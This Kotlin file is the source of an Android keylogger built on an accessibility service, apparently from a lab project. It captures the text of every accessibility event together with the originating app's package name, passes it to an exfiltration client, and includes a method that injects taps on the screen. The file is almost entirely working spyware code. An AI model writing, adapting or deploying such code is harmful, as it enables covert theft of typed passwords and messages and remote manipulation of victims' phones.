package com.lab.keylogger

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.graphics.Path
import android.view.accessibility.AccessibilityEvent

class KeylogService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        val pkg = event.packageName?.toString() ?: ""
        val text = event.text?.joinToString(" ") ?: ""
        if (text.isNotBlank()) {
            ExfilClient.send("$pkg|$text")
        }
    }
    override fun onInterrupt() {}

    fun tap(x: Float, y: Float) {
        val path = Path().apply { moveTo(x, y) }
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 50))
            .build()
        dispatchGesture(gesture, null, null)
    }
}
